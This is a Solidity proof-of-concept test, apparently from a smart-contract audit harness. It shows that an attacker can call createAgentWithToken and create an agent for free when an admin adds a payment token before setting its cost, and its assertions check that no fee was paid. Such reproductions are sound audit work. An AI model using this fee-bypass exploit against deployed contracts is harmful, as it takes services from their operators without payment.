// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9102_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _attacker(address(this)); // admin performs the enabling action

        // Admin adds the payment token but has not yet set a creation cost.
        // paymentOpCostMp defaults to 0, so createAgent charges nothing.
        blueprint.addPaymentAddress(address(mockToken));

        uint256 balBefore = mockToken.balanceOf(attacker);

        bytes memory data = abi.encodeCall(
            blueprint.createAgentWithToken,
            (projectId, "base64Proposal", address(0), "https://server.example", address(mockToken))
        );
        vm.prank(attacker);
        bool ok = _bypass("createAgentWithZeroCostToken", address(blueprint), data);
        assertTrue(ok, "createAgentWithToken failed");

        // Agent was created but attacker paid zero fees.
        assertEq(mockToken.balanceOf(attacker), balBefore, "attacker paid a fee");
        assertEq(mockToken.balanceOf(attacker), 0, "expected zero payment");
    }
}
